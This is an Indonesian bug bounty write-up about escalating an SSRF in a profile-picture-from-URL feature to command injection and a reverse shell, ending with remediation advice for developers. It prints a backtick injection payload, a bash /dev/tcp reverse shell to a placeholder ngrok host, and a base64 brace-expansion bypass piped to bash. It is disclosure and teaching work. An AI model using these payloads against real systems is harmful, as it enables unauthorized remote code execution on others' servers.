---
title: '[BUG BOUNTY] Escalation SSRF to RCE'
date: '2023-02-01T02:47:29+07:00'
lastmod: '2026-12-14T03:00:00+07:00'
url: /escalation-ssrf-to-rce/
author: Danang Avan Maulana
categories:
- Bug Bounty
tags:
- Bug Bounty
- RCE
- SSRF
description: 'Cerita bug bounty saat SSRF di fitur upload foto profil dari URL ternyata bisa dieskalasi menjadi command injection dan reverse shell dengan severity critical.'
wp_id: 4444
cover:
  image: Screenshot_3.png
  alt: '[BUG BOUNTY] Escalation SSRF to RCE'
  relative: true
authors:
- dalpan
---

Halo, bug hunter! Di tulisan pertama saya tahun 2023 ini, saya ingin berbagi cara saya mendapat bounty $1000 pertama tahun ini dari kerentanan yang awalnya hanya *informative* lalu naik menjadi *critical*. Caranya dengan mengeskalasi SSRF, yang di beberapa program seperti Google pun sering dianggap fitur, menjadi *remote code execution* (RCE).

### Case #1: Menemukan SSRF

Saat *footprinting* berbagai menu, ada satu fitur yang menarik perhatian saya, yaitu “*Upload profile picture from URL*”.

Saya langsung memasukkan URL dari *Burp Collaborator*. Hasilnya, server target mengirim request ke Collaborator, dan alamat IP server ikut terlihat.

![](Screenshot_1.png)

Tapi itu belum cukup. Fitur ini memang dirancang untuk mengambil gambar dari URL, jadi wajar jika server mengirim request ke luar. Jika saya laporkan saat itu, hasilnya kemungkinan besar hanya *informative*.

### Case #2: Command injection yang tak terduga

Setelah membaca berbagai referensi tentang cara mengeskalasi SSRF, saya teringat bahwa input URL itu sama sekali tidak memfilter karakter. Dugaan saya, URL tersebut diteruskan ke perintah shell (misalnya `curl` atau `wget`) di server. Dengan modal yakin, saya menyisipkan perintah sederhana seperti `id` dan `whoami` di dalam *backtick* pada parameter palsu di URL SSRF saya:

```
https://collaborator/ssrf.png?id=`whoami`
```

Hasilnya, perintah tersebut tereksekusi dan output-nya ikut terkirim ke Collaborator.

![](SSRF-1.png)

### Case #3: Bypass spasi untuk reverse shell

Sebenarnya Case #2 sudah cukup untuk dilaporkan. Tapi perintah yang mengandung spasi seperti `cat /etc/passwd` tidak tereksekusi, sehingga saya sempat ragu apakah ini benar-benar command injection. Kemungkinan besar spasi di URL memutus perintahnya, jadi saya perlu cara menjalankan perintah tanpa spasi.

Saya mencoba *reverse shell*, dengan ngrok sebagai *forwarder* dan netcat sebagai *listener*. Perintah yang ingin dijalankan:

```
bash -i >& /dev/tcp/NGROK_HOST/NGROK_PORT 0>&1
```

Agar tidak ada spasi, perintah itu saya encode ke base64, lalu didecode dan dijalankan memakai *brace expansion* Bash (`{a,b}` dibaca sebagai `a b`):

```
https://collaborator/ssrf.png?id=`{echo,BASE64_PAYLOAD}|{base64,-d}|bash`
```

![](Screenshot_3.png)

Reverse shell berhasil, seperti terlihat pada gambar di atas. Saya tidak melangkah lebih jauh dan langsung melaporkannya. Hasilnya, laporan dinilai *critical* 😀

Pelajaran untuk developer: jangan pernah meneruskan input pengguna ke perintah shell. Ambil URL dengan library HTTP bawaan bahasa pemrograman, validasi skema dan host-nya, lalu blokir akses ke alamat internal untuk mencegah SSRF.

![](SSRF-to-RCE.png)
